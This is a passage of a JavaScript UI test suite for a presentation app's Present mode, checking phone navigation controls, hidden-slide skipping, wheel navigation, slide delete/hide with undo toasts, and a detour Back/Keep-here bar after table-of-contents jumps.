        }
        const count = () => (_$("[data-testid='present-nav-count']").textContent || "").trim();
        const k0 = _wp5Key(), c0 = count();
        if (!/^\d+ \/ \d+$/.test(c0)) throw new Error(`slide count shows ${JSON.stringify(c0)}`);
        _click("[data-testid='present-nav-next']");
        await _waitFor(() => _wp5Key() !== k0, 2500).catch(() => { throw new Error("Next did not change the slide"); });
        if (count() === c0) throw new Error("the slide count did not change after Next");
        _click("[data-testid='present-nav-prev']");
        await _waitFor(() => _wp5Key() === k0, 2500).catch(() => { throw new Error("Previous did not go back"); });
        _click("[data-testid='present-nav-exit']");
        await _waitFor(() => !_wp5Fs(), 2500).catch(() => { throw new Error("the exit button did not leave Present"); });
      });
      await _wp5Enter(); await _wait(200);
      if (_$("[data-testid='present-nav-bar']")) throw new Error("the phone bar shows in wide Present");
      if (!_$$(".slide-nav-btn").some((b) => b.getBoundingClientRect().width > 0)) throw new Error("wide Present lost its floating controls");
    });
  }},
  { name: "phone Present: a long table header stays whole in one line; a flow loop label is vertical", fn: async () => {
    // 5 columns: with equal columns the long header does not fit its column.
    const table = { type: "table", headers: ["Id", "Q1", "Q2", "Q3", "Improvement"], rows: [["a", "1", "2", "3", "3x"], ["b", "4", "5", "6", "7x"]] };
    const flow = { type: "flow", direction: "vertical", loop: true, loopLabel: "NRW loop label", items: [{ label: "One", icon: "Circle" }, { label: "Two", icon: "Circle" }, { label: "Three", icon: "Circle" }] };
    await _nrwOnSlide([{ type: "heading", text: "NRW-table", size: "md" }, table, flow], null, "NRW-table", async () => {
      await _nrwPhonePresent(async (c, R) => {
        _nrwAllInside(c, R);
        const h = _nrwByText(c, "Improvement");
        if (!h) throw new Error("table header not found");
        const cs = getComputedStyle(h), hr = h.getBoundingClientRect(), k = hr.width / h.offsetWidth;
        const oneLine = (parseFloat(cs.fontSize) * 1.35 + parseFloat(cs.paddingTop) + parseFloat(cs.paddingBottom) + 2) * k;
        if (hr.height > oneLine) throw new Error(`the header 'Improvement' is ${Math.round(hr.height)} px high, one line is ${Math.round(oneLine)} px: the word is split`);
        if (h.scrollWidth > h.clientWidth + 1) throw new Error("the header 'Improvement' is wider than its column");
        const short = _nrwByText(c, "Q1").getBoundingClientRect();
        if (hr.width < short.width * 1.5) throw new Error(`the long header column (${Math.round(hr.width)} px) is not wider than a short column (${Math.round(short.width)} px)`);
        const lbl = _$$("text", c).find((t) => (t.textContent || "").includes("NRW loop label"));
        if (!lbl) throw new Error("loop label not found");
        const lr = lbl.getBoundingClientRect();
        if (lr.height <= lr.width) throw new Error(`loop label box is ${Math.round(lr.width)}x${Math.round(lr.height)}, expected a vertical label`);
      });
    });
  }},
  { name: "phone Present: the bar steps over a hidden slide in the two directions", fn: async () => {
    await _nrwOnSlide([{ type: "heading", text: "NRW hidden" }], { hidden: true }, "NRW hidden", async () => {
      const k1 = _wp5Key();
      document.activeElement?.blur?.(); _key("ArrowRight");
      await _waitFor(() => _wp5Key() && _wp5Key() !== k1, 2500).catch(() => { throw new Error("could not move to the third slide"); });
      await _wp5bPhone(async () => {
        await _nrwEnter(); await _wait(300); await _mrdFrame();
        const s0 = _wp5Sel().slideIdx;
        _click("[data-testid='present-nav-prev']");
        await _waitFor(() => _wp5Sel().slideIdx === s0 - 2, 2500).catch(() => { throw new Error(`Previous did not step over the hidden slide (index ${_wp5Sel().slideIdx}, start ${s0})`); });
        if ((_nrwContent()?.textContent || "").includes("NRW hidden")) throw new Error("the hidden slide is on screen in Present");
        _click("[data-testid='present-nav-next']");
        await _waitFor(() => _wp5Sel().slideIdx === s0, 2500).catch(() => { throw new Error(`Next did not step over the hidden slide (index ${_wp5Sel().slideIdx}, start ${s0})`); });
        await _wp5Exit();
      });
    });
  }},
  { name: "phone editor: an edit on the portrait canvas changes the text only, not the layout fields", fn: async () => {
    const grid = { type: "grid", cols: 4, gap: 16, style: { alignItems: "stretch" }, items: [_nrwCard("NRW Scope", "only the project"), _nrwCard("Deps", "audit first"), _nrwCard("Secrets", "out of reach"), _nrwCard("Costly", "a human step")] };
    const flow = { type: "flow", items: ["Step A", "Step B", "Step C", "Step D", "Step E"].map((label) => ({ label, icon: "Circle" })) };
    const head = { type: "heading", text: "NRW head", size: "4xl", maxWidth: "60%" };
    // Layout fields the narrow view replaces at render time. None can change in the deck.
    const layout = (bl) => JSON.stringify((bl || []).map((b) => ({ t: b.type, cols: b.cols, gap: b.gap, style: b.style, direction: b.direction, size: b.size, maxWidth: b.maxWidth, align: b.align, h: b.h,
      cells: (b.items || []).map((c) => (c && c.blocks ? c.blocks.map((x) => ({ align: x.align, size: x.size, maxWidth: x.maxWidth })) : null)) })));
    await _nrwOnSlide([head, grid, flow], null, "NRW head", async () => {
      const before = layout(_wp5Cur().blocks);
      await _nrwPhoneEditor(async (vp) => {
        if (_nrwTracks(_nrwGrid(vp)) !== 2) throw new Error("the phone editor grid is not the narrow 2-up view");
        await _tlEdit("NRW Scope", "NRW Scope 2");
        await _tlEdit("Step A", "Step A2");
        await _tlEdit("NRW head", "NRW head 2");
      });
      const bl = _wp5Cur().blocks || [];
      const g = bl.find((b) => b.type === "grid"), f = bl.find((b) => b.type === "flow"), h = bl.find((b) => b.type === "heading");
      if (g?.items?.[0]?.blocks?.[0]?.text !== "NRW Scope 2") throw new Error("the grid cell edit was not saved");
      if (f?.items?.[0]?.label !== "Step A2") throw new Error("the flow label edit was not saved");
      if (h?.text !== "NRW head 2") throw new Error("the heading edit was not saved");
      const after = layout(bl);
      if (after !== before) throw new Error(`an edit on the portrait canvas changed layout fields: ${after} (before: ${before})`);
    });
  }},
]);

// v13.83 Present: Del / Backspace delete the current slide, H hides it (or
// shows a hidden detour slide), each with an undo toast and one undo step.
// Test deck: module A (title card) = A1, A2; module B = B1, B2 (hidden), B3.
const _pdhSlide = (t, hidden) => ({ ...(hidden ? { hidden: true } : {}), blocks: [{ type: "heading", text: t }] });
const _pdhDeck = (items) => { const d = JSON.parse(JSON.stringify(VELA_TEST_STARTUP_PATCH)); delete d.session; d.lanes = [{ id: "pdh-lane", title: "PDH Lane", items }]; return d; };
const _pdhMain = () => _pdhDeck([
  { id: "pdh-a", title: "PDH Module A", presentCard: true, slides: [_pdhSlide("PDHA1"), _pdhSlide("PDHA2")] },
  { id: "pdh-b", title: "PDH Module B", slides: [_pdhSlide("PDHB1"), _pdhSlide("PDHB2", true), _pdhSlide("PDHB3")] },
]);
const _pdhOn = (t) => { const r = _sesUiRoot(); return !!r && _$$("[data-block-type]", r).some((el) => (el.textContent || "").includes(t)); };
const _pdhToast = () => _$("[data-testid='present-undo-toast']");
const _pdhMsg = () => _$("[data-testid='present-undo-msg']")?.textContent || null;
const _pdhNav = (t) => _$$("span").some((s) => s.textContent === t);
const _pdhPast = () => _hooks().getHistoryCounts().past;
// One action adds at most one undo step (the history keeps at most 50).
const _pdhOneStep = (before) => { const p = _pdhPast(); if (p !== Math.min(before + 1, 50)) throw new Error(`expected one undo step, past ${before} -> ${p}`); };
const _pdhSel = (idx, text) => _waitFor(() => { const s = _pdSel(); return s && s.slideIdx === idx && _pdhOn(text); }, 1500)
  .catch(() => { throw new Error(`expected slide ${idx} (${text}), got ${JSON.stringify(_pdSel())}`); });
const _pdhStart = async (deck) => {
  const hooks = _sesUiNeedHooks();
  if (!VELA_TEST_STARTUP_PATCH || !hooks.restoreStartupDeck || !hooks.getHistoryCounts) throw new Error("test hooks missing");
  await _exitFullscreen();
  await _sesImport(deck);
  await _waitFor(() => hooks.getDeckStateForTest()?.firstItemTitle === deck.lanes[0].items[0].title, 2000).catch(() => { throw new Error("test deck not loaded"); });
  await _sesUiPresent();
  await _wait(150);
  document.activeElement?.blur?.();
};
const _pdhEnd = async () => { await _exitFullscreen(); _hooks().restoreStartupDeck?.(); await _wait(150); };
const _pdhStep = async (key) => { document.activeElement?.blur?.(); _key(key); await _wait(150); };

// v13.90 Present: the wheel moves on from a module with no slides (a title
// card only), and it skips modules with nothing to present, as the keys do.
// Deck: A = A1; B = title card, no slides; C = C1; D = no slides, no card; E = E1.
const _pwDeck = () => _pdhDeck([
  { id: "pw-a", title: "PW Module A", slides: [_pdhSlide("PWA1")] },
  { id: "pw-b", title: "PW Module B", presentCard: true, slides: [] },
  { id: "pw-c", title: "PW Module C", slides: [_pdhSlide("PWC1")] },
  { id: "pw-d", title: "PW Module D", slides: [] },
  { id: "pw-e", title: "PW Module E", slides: [_pdhSlide("PWE1")] },
]);
// Import gives new module ids: name a module by its position (0 = A).
const _pwWhere = () => {
  const st = _hooks().getDeckStateForTest(), ids = (_hooks().getDeckTextsForTest() || []).map((m) => m.id);
  return `${"ABCDE"[ids.indexOf(st.selectedId)] || "?"}#${st.slideIndex}`;
};
const _pwAt = async (dy, want) => {
  const r = _sesUiRoot();
  if (!r) throw new Error("Present root missing");
  await _wait(250); // past the 200 ms wheel reset
  r.dispatchEvent(new WheelEvent("wheel", { deltaY: dy, deltaMode: 0, bubbles: true, cancelable: true }));
  await _waitFor(() => _pwWhere() === want, 1500).catch(() => { throw new Error(`wheel ${dy}: expected ${want}, got ${_pwWhere()}`); });
};
uiSuite("present-wheel-empty-module", [
  { name: "PW1: wheel leaves a module with no slides (title card only) both ways and skips a module with nothing to present", fn: async () => {
    try {
      await _pdhStart(_pwDeck());
      await _waitFor(() => _pwWhere() === "A#0", 1500).catch(() => { throw new Error("Present did not open on A1: " + _pwWhere()); });
      await _pwAt(300, "B#0");   // A1 -> B title card
      await _pwAt(300, "C#0");   // B (no slides) -> C1: the wheel was stuck here
      await _pwAt(300, "E#0");   // C1 -> E1: D has nothing to present
      await _pwAt(-300, "C#0");  // E1 -> C1: D skipped back too
      await _pwAt(-300, "B#0");  // C1 -> B title card
      await _pwAt(-300, "A#0");  // B (no slides) -> A1
    } finally { await _pdhEnd(); }
  }},
]);

uiSuite("present-del-hide", [
  { name: "PDH1: title card is a no-op; Del deletes, lands on the next slide, toast; Undo button restores it in Present", fn: async () => {
    try {
      await _pdhStart(_pdhMain());
      // Present opens on the first real slide; the title card is one step back.
      await _pdhSel(1, "PDHA1");
      await _pdhStep("ArrowLeft");
      await _waitFor(() => _pdSel()?.slideIdx === 0 && !_pdhOn("PDHA1"), 1500).catch(() => { throw new Error("did not reach the title card"); });
      const p0 = _pdhPast();
      _key("Delete");
      await _waitFor(() => _pdhNav("Title card — nothing to remove"), 1000).catch(() => { throw new Error("no title-card notice"); });
      _key("h"); await _wait(150);
      if (_pdhPast() !== p0 || _pdhToast()) throw new Error("Del/H on the title card changed the deck");
      await _pdhStep("ArrowRight");
      await _pdhSel(1, "PDHA1");
      const p1 = _pdhPast();
      _key("Delete");
      await _waitFor(() => _pdhMsg() === "Slide deleted", 1000).catch(() => { throw new Error("no 'Slide deleted' toast"); });
      _pdhOneStep(p1);
      await _pdhSel(1, "PDHA2");
      const toast = _pdhToast();
      if (toast.getAttribute("role") !== "status") throw new Error("toast has no role=status");
      if (getComputedStyle(toast).pointerEvents !== "none") throw new Error("toast row takes pointer events");
      const btn = _$("[data-testid='present-undo-btn']");
      if (!btn || getComputedStyle(btn).pointerEvents !== "auto") throw new Error("Undo button is not clickable");
      if (!/^(Ctrl\+Z|⌘Z)$/.test(_$("[data-testid='present-undo-hint']")?.textContent || "")) throw new Error("no undo key hint");
      const f1 = _hooks().getHistoryCounts().future;
      _click(btn);
      await _waitFor(() => !_pdhToast(), 1500).catch(() => { throw new Error("Undo did not close the toast"); });
      await _pdhSel(1, "PDHA1");
      if (_hooks().getHistoryCounts().future !== f1 + 1) throw new Error("Undo did not take exactly one step");
      if (_$("header") || !_hooks().getDeckStateForTest().fullscreen) throw new Error("Undo left Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDH2: H hides, lands in the next module (no extra skip); Ctrl+Z restores the slide and closes the toast", fn: async () => {
    try {
      await _pdhStart(_pdhMain());
      await _pdhStep("ArrowRight");
      await _pdhSel(2, "PDHA2");
      const p = _pdhPast();
      _key("h");
      await _waitFor(() => _pdhMsg() === "Slide hidden", 1000).catch(() => { throw new Error("no 'Slide hidden' toast"); });
      _pdhOneStep(p);
      await _pdhSel(0, "PDHB1");
      await _wait(400);
      if (!_pdhOn("PDHB1")) throw new Error("Present moved again after the hide");
      _key("z", { ctrlKey: true });
      await _waitFor(() => !_pdhToast(), 1500).catch(() => { throw new Error("Ctrl+Z did not close the toast"); });
      await _pdhSel(2, "PDHA2");
      if (_$("header")) throw new Error("Ctrl+Z left Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDH3: Backspace deletes and skips hidden slides; last slide lands back; modifiers, repeat, text fields and dialogs are ignored", fn: async () => {
    const tok = {};
    let input = null;
    try {
      await _pdhStart(_pdhMain());
      await _pdhStep("ArrowRight"); await _pdhStep("ArrowRight");
      await _pdhSel(0, "PDHB1");
      const p0 = _pdhPast();
      _key("Backspace", { ctrlKey: true }); _key("Delete", { altKey: true }); _key("Delete", { metaKey: true });
      _key("H", { shiftKey: true }); _key("h", { ctrlKey: true }); _key("Delete", { repeat: true });
      VELA_OPEN_CHROME.modals.add(tok); _key("Delete"); _key("h"); VELA_OPEN_CHROME.modals.delete(tok);
      input = document.createElement("input"); document.body.appendChild(input); input.focus(); _key("Backspace"); _key("h"); input.remove(); input = null;
      await _wait(200);
      if (_pdhPast() !== p0 || _pdhToast() || !_pdhOn("PDHB1")) throw new Error("an ignored key changed the deck");
      await _pdhStep("Backspace");
      await _waitFor(() => _pdhMsg() === "Slide deleted", 1000).catch(() => { throw new Error("Backspace did not delete"); });
      _pdhOneStep(p0);
      await _pdhSel(1, "PDHB3");
      _key("z", { ctrlKey: true });
      await _pdhSel(0, "PDHB1");
      await _pdhStep("ArrowRight");
      await _pdhSel(2, "PDHB3");
      await _pdhStep("Delete");
      await _pdhSel(0, "PDHB1");
      _key("z", { ctrlKey: true });
      await _pdhSel(2, "PDHB3");
      if (_pdhToast()) throw new Error("toast still open after undo");
    } finally { VELA_OPEN_CHROME.modals.delete(tok); input?.remove(); await _pdhEnd(); }
  }},
  { name: "PDH4: the last visible slide cannot be deleted or hidden", fn: async () => {
    try {
      await _pdhStart(_pdhDeck([{ id: "pdh-s", title: "PDH Solo", slides: [_pdhSlide("PDHS1"), _pdhSlide("PDHS2", true)] }]));
      await _pdhSel(0, "PDHS1");
      const p = _pdhPast();
      _key("Delete");
      await _waitFor(() => _pdhNav("Can't remove the last visible slide"), 1000).catch(() => { throw new Error("no block notice for Del"); });
      await _pdhStep("h");
      await _pdhStep("Backspace");
      if (_pdhPast() !== p || _pdhToast() || !_pdhOn("PDHS1")) throw new Error("the last visible slide was changed");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDH5: H on a hidden detour slide shows it and stays; undo hides it again and keeps the detour", fn: async () => {
    let past = null;
    try {
      await _exitFullscreen();
      _hooks().restoreStartupDeck(); await _wait(200);
      await _selectFirstModule();
      past = await _pdPrepare();
      await _pdEnterPresent();
      await _pdJump(false);
      const at = _pdSel();
      const p = _pdhPast();
      _key("h");
      await _waitFor(() => _pdhMsg() === "Slide shown", 1000).catch(() => { throw new Error("no 'Slide shown' toast"); });
      _pdhOneStep(p);
      if (_hooks().getCurrentSlideForTest()?.hidden) throw new Error("H did not show the hidden slide");
      await _wait(300);
      if (!_pdSame(_pdSel(), at) || !_pdOnSlide("PDBACKUP")) throw new Error("H moved off the detour slide");
      _key("z", { ctrlKey: true });
      await _waitFor(() => !_pdhToast() && _hooks().getCurrentSlideForTest()?.hidden, 1500).catch(() => { throw new Error("Ctrl+Z did not hide the slide again"); });
      await _wait(300);
      if (!_pdSame(_pdSel(), at) || !_pdOnSlide("PDBACKUP")) throw new Error("undo moved off the detour slide");
    } finally { await _exitFullscreen(); if (past != null) await _mrdUndoTo(past); }
  }},
  { name: "PDH6: editor Del is unchanged (no toast); Backspace/H do nothing in the editor and the Presenter View", fn: async () => {
    try {
      await _pdhStart(_pdhMain());
      await _pdhStep("s");
      await _waitFor(() => _$("[data-testid='presenter-view']"), 1500).catch(() => { throw new Error("Presenter view did not open"); });
      const p0 = _pdhPast();
      await _pdhStep("h"); await _pdhStep("Backspace");
      if (_pdhPast() !== p0 || _pdhToast()) throw new Error("H/Backspace acted in the Presenter View");
      await _pdhStep("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      await _exitFullscreen();
      await _pdhStep("ArrowRight");
      await _waitFor(() => _pdSel()?.slideIdx === 1, 1500).catch(() => { throw new Error("editor did not reach slide 2"); });
      const p1 = _pdhPast();
      await _pdhStep("h"); await _pdhStep("Backspace");
      if (_pdhPast() !== p1) throw new Error("H/Backspace changed the deck in the editor");
      await _pdhStep("Delete");
      await _waitFor(() => _pdSel()?.slideIdx === 0, 1500).catch(() => { throw new Error("editor Del did not go to the previous slide"); });
      _pdhOneStep(p1);
      if (_pdhToast()) throw new Error("editor Del shows the Present undo toast");
      if (_hooks().getCurrentSlideForTest()?.blocks?.[0]?.text !== "PDHA1") throw new Error("editor Del removed the wrong slide");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDH7: Student mode: Del, Backspace and H do nothing in Present (no deck change, no undo step, no toast)", fn: async () => {
    try {
      await _pdhStart(_pdhMain());
      await _pdhSel(1, "PDHA1");
      _click("[data-testid='student-toggle']");
      await _waitFor(() => _$("[data-teacher-panel]"), 3000).catch(() => { throw new Error("student mode did not turn on"); });
      const p0 = _pdhPast(), d0 = _paeAll();
      for (const k of ["Delete", "Backspace", "h"]) await _pdhStep(k);
      await _wait(300);
      if (_pdhPast() !== p0 || _paeAll() !== d0) throw new Error(`a key changed the deck in student mode: ${_paeAll()}`);
      if (_pdhToast() || ["Slide deleted", "Slide hidden", "Can't remove the last visible slide", "Title card — nothing to remove"].some(_pdhNav)) throw new Error("a toast shows in student mode");
      await _pdhSel(1, "PDHA1");
    } finally {
      if (_$("[data-teacher-panel]")) { _click("[data-testid='student-toggle']"); await _waitFor(() => !_$("[data-teacher-panel]"), 2000).catch(() => {}); }
      await _pdhEnd();
    }
  }},
]);

// v13.84 Present detour bar: every Present TOC jump to another slide shows a
// Back / Keep here bar. Back (button, B, Esc, Alt+←) returns to the slide before
// the FIRST jump, held by slide identity; Keep here (button, K) closes it.
// Test deck: module A (title card) = A1..A4; module B = B1, B2 (hidden), B3.
const _pdbDeck = () => _pdhDeck([
  { id: "pdb-a", title: "PDB Module A", presentCard: true, slides: [_pdhSlide("PDBA1"), _pdhSlide("PDBA2"), _pdhSlide("PDBA3"), _pdhSlide("PDBA4")] },
  { id: "pdb-b", title: "PDB Module B", slides: [_pdhSlide("PDBB1"), { hidden: true, blocks: [{ type: "heading", text: "PDBB2" }, { type: "text", text: "zqxpdb word" }] }, _pdhSlide("PDBB3")] },
]);
const _pdbBar = () => _$("[data-testid='detour-bar']");
const _pdbBackText = () => _$("[data-testid='detour-back']")?.textContent || "";
// Import gives modules new ids: the heading text names the module and slide.
const _pdbAt = (id, idx, text) => _waitFor(() => { const s = _pdSel(); return s && s.slideIdx === idx && _pdhOn(text); }, 1500)
  .catch(() => { throw new Error(`expected ${id} slide ${idx} (${text}), got ${JSON.stringify(_pdSel())}`); });
// Open the Present TOC, type a word, and click the row that shows `text`.
const _pdbJump = async (word, text) => {
  document.activeElement?.blur?.();
  _key("e", { ctrlKey: true });
  await _waitFor(_hfeTocOpen, 2000).catch(() => { throw new Error("the Present TOC did not open"); });
  await _wait(150);
  _type(_psnInput(), word);
  const row = await _waitFor(() => _psnRows().find((r) => (r.textContent || "").includes(text)), 1500).catch(() => { throw new Error(`no TOC row for ${text}`); });
  _click(row);
  await _waitFor(() => !_hfeTocOpen() && _pdhOn(text), 1500).catch(() => { throw new Error(`the jump did not show ${text}`); });
  await _wait(150);
  document.activeElement?.blur?.();
};
const _pdbNoBar = async (why) => { await _wait(150); if (_pdbBar()) throw new Error(why); };
uiSuite("present-detour-back", [
  { name: "PDB1: a row jump to a visible slide in another module shows the bar; arrows move on and it stays; B returns", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdbAt("pdb-a", 1, "PDBA1");
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      if (_pdbBar()) throw new Error("normal navigation shows the bar");
      await _pdbJump("PDBB3", "PDBB3");
      await _pdbAt("pdb-b", 2, "PDBB3");
      if (!_pdbBar()) throw new Error("no bar after a jump to a visible slide");
      if (!_pdbBackText().includes("PDBA2")) throw new Error("the Back label does not name the return slide: " + _pdbBackText());
      await _pdhStep("ArrowLeft");
      await _pdbAt("pdb-b", 0, "PDBB1"); // the hidden B2 is skipped
      await _pdhStep(" ");
      await _pdbAt("pdb-b", 2, "PDBB3");
      if (!_pdbBar()) throw new Error("the bar closed when the arrows moved on");
      await _pdhStep("b");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbNoBar("the bar stays after Back");
      if (_$("header")) throw new Error("Back left Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB2: a jump to a hidden slide shows the bar and no auto-skip; → goes to the next visible slide; Esc returns, Present stays", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbJump("zqxpdb", "PDBB2");
      await _wait(400); // the hidden-slide auto-skip must not move off the jump target
      await _pdbAt("pdb-b", 1, "PDBB2");
      if (!_pdbBar()) throw new Error("no bar after a jump to a hidden slide");
      if (_slideCounterEl()) throw new Error("the hidden slide shows a slide number");
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-b", 2, "PDBB3");
      if (!_pdbBar()) throw new Error("the bar closed when → moved on");
      await _pdhStep("Escape");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbNoBar("the bar stays after Esc");
      if (_$("header")) throw new Error("Esc with the bar left Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB3: chained jumps keep the first return point; Alt+← returns (default prevented); the Back button returns", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbJump("PDBB3", "PDBB3");
      await _pdbJump("PDBA4", "PDBA4");
      await _pdbAt("pdb-a", 4, "PDBA4");
      await _pdbJump("PDBB1", "PDBB1");
      if (!_pdbBackText().includes("PDBA2")) throw new Error("a chained jump changed the return point: " + _pdbBackText());
      const ev = new KeyboardEvent("keydown", { key: "ArrowLeft", altKey: true, bubbles: true, cancelable: true });
      document.body.dispatchEvent(ev);
      if (!ev.defaultPrevented) throw new Error("Alt+← did not prevent the browser back");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbNoBar("the bar stays after Alt+←");
      await _pdbJump("PDBB3", "PDBB3");
      _click("[data-testid='detour-back']");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbNoBar("the bar stays after the Back button");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB4: K and Keep here close the bar and stay; a jump to the current slide shows no bar; leaving Present closes it", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbJump("PDBA2", "PDBA2");
      await _pdbNoBar("a jump to the current slide shows the bar");
      await _pdbJump("PDBB3", "PDBB3");
      await _pdhStep("k");
      await _pdbNoBar("K did not close the bar");
      await _pdbAt("pdb-b", 2, "PDBB3");
      await _pdbJump("PDBA4", "PDBA4");
      if (!_pdbBackText().includes("PDBB3")) throw new Error("the return point after K is not the slide kept: " + _pdbBackText());
      _click("[data-testid='detour-keep']");
      await _pdbNoBar("Keep here did not close the bar");
      await _pdbAt("pdb-a", 4, "PDBA4");
      await _pdbJump("PDBB1", "PDBB1");
      if (!_pdbBar()) throw new Error("no bar before leaving Present");
      await _exitFullscreen();
      await _pdbNoBar("the bar stays after leaving Present");
      await _sesUiPresent();
      await _pdbNoBar("the bar shows again after re-entering Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB5: a slide deleted or put back before the return slide: Back still lands on the return slide", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight"); await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 3, "PDBA3");
      await _pdbJump("PDBB3", "PDBB3");
      for (const t of ["PDBB1", "PDBA4", "PDBA3", "PDBA2"]) { await _pdhStep("ArrowLeft"); await _waitFor(() => _pdhOn(t), 1500).catch(() => { throw new Error("← did not reach " + t); }); }
      // Delete A2 (before the return slide), then undo: A2 comes back before it.
      await _pdhStep("Delete");
      await _waitFor(() => _pdhMsg() === "Slide deleted", 1000).catch(() => { throw new Error("no 'Slide deleted' toast"); });
      if (!_pdbBar()) throw new Error("the bar closed when a different slide was deleted");
      _key("z", { ctrlKey: true });
      await _pdbAt("pdb-a", 2, "PDBA2");
      if (!_pdbBar()) throw new Error("the bar is gone after undo");
      await _pdhStep("b");
      await _pdbAt("pdb-a", 3, "PDBA3");
      // Again, now with the delete kept: the return slide moves up by one.
      await _pdbJump("PDBB3", "PDBB3");
      for (const t of ["PDBB1", "PDBA4", "PDBA3", "PDBA2"]) { await _pdhStep("ArrowLeft"); await _waitFor(() => _pdhOn(t), 1500).catch(() => { throw new Error("← did not reach " + t); }); }
      await _pdhStep("Delete");
      await _pdbAt("pdb-a", 2, "PDBA3");
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 3, "PDBA4");
      await _pdhStep("b");
      await _pdbAt("pdb-a", 2, "PDBA3");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB6: the return slide deleted closes the bar; B then does nothing", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbJump("PDBB3", "PDBB3");
      for (const t of ["PDBB1", "PDBA4", "PDBA3", "PDBA2"]) { await _pdhStep("ArrowLeft"); await _waitFor(() => _pdhOn(t), 1500).catch(() => { throw new Error("← did not reach " + t); }); }
      await _pdhStep("Delete");
      await _pdbAt("pdb-a", 2, "PDBA3");
      await _pdbNoBar("the bar stays after its return slide was deleted");
      await _pdhStep("b");
      await _pdbAt("pdb-a", 2, "PDBA3");
      if (_$("header")) throw new Error("B left Present");
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB7: B / K / Alt+← ignored in a text field, with a dialog open, with Ctrl or Shift, when held; Presenter view badge text", fn: async () => {
    const token = {};
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      await _pdbJump("PDBB3", "PDBB3");
      _key("e", { ctrlKey: true });
      await _waitFor(_hfeTocOpen, 2000);
      await _wait(150);
      _psnInput().focus();
      for (const k of ["b", "k"]) _key(k);
      _key("ArrowLeft", { altKey: true });
      await _wait(200);
      if (!_pdbBar() || !_pdhOn("PDBB3")) throw new Error("a key in the search field acted on the bar");
      _key("Escape"); // the first Esc may only clear the search text
      await _wait(150);
      if (_hfeTocOpen()) _key("Escape");
      await _waitFor(() => !_hfeTocOpen(), 1500).catch(() => { throw new Error("Esc did not close the TOC"); });
      await _wait(150);
      if (!_pdbBar() || !_pdhOn("PDBB3")) throw new Error("Esc that closed the TOC also went back");
      document.activeElement?.blur?.();
      // (A real dialog owns the arrow keys itself; this token checks B / K only.)
      VELA_OPEN_CHROME.modals.add(token);
      for (const k of ["b", "k"]) _key(k);
      await _wait(200);
      VELA_OPEN_CHROME.modals.delete(token);
      if (!_pdbBar() || !_pdhOn("PDBB3")) throw new Error("a key acted on the bar while a dialog was open");
      _key("b", { ctrlKey: true }); _key("B", { shiftKey: true }); _key("k", { metaKey: true }); _key("b", { repeat: true }); _key("k", { repeat: true });
      await _wait(200);
      if (!_pdbBar() || !_pdhOn("PDBB3")) throw new Error("a modified or held key acted on the bar");
      await _pdhStep("s");
      const badge = await _waitFor(() => _$("[data-testid='presenter-detour']"), 1500).catch(() => { throw new Error("Presenter view shows no detour badge"); });
      const txt = badge.textContent || "";
      if (!txt.includes("B back to PDB Module A · PDBA2") || !txt.includes("K keep here")) throw new Error("badge text: " + txt);
      await _pdhStep("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
    } finally { VELA_OPEN_CHROME.modals.delete(token); await _pdhEnd(); }
  }},
  { name: "PDB8: Keep here (K or the button) on a hidden jump slide: you stay, no slide number; → moves on; ← skips the hidden slide", fn: async () => {
    try {
      await _pdhStart(_pdbDeck());
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
      for (const how of ["K", "button"]) {
        await _pdbJump("zqxpdb", "PDBB2");
        await _pdbAt("pdb-b", 1, "PDBB2");
        if (how === "K") await _pdhStep("k"); else _click("[data-testid='detour-keep']");
        await _pdbNoBar(`Keep here (${how}) did not close the bar`);
        await _wait(400); // the hidden-slide auto-skip must not move off the kept slide
        await _pdbAt("pdb-b", 1, "PDBB2");
        if (_slideCounterEl()) throw new Error(`the kept hidden slide shows a slide number (${how})`);
        await _pdhStep("ArrowRight");
        await _pdbAt("pdb-b", 2, "PDBB3");
        await _pdhStep("ArrowLeft");
        await _pdbAt("pdb-b", 0, "PDBB1"); // the hidden B2 is skipped again
      }
    } finally { await _pdhEnd(); }
  }},
  { name: "PDB9: story slide after a jump: Esc zooms out first and the bar stays; the next Esc goes back", fn: async () => {
    try {
      await _pdhStart(_pdhDeck([
        { id: "pdb-a", title: "PDB Module A", presentCard: true, slides: [_pdhSlide("PDBA1"), _pdhSlide("PDBA2")] },
        { id: "pdb-s", title: "PDB Story", slides: [_pdhSlide("PDBS1"), { story: true, blocks: [{ type: "heading", text: "PDBS2" }, ..._wp5Imgs(2)] }] },
      ]));
      await _pdhStep("ArrowRight");
      await _pdbAt("pdb-a", 2, "PDBA2");
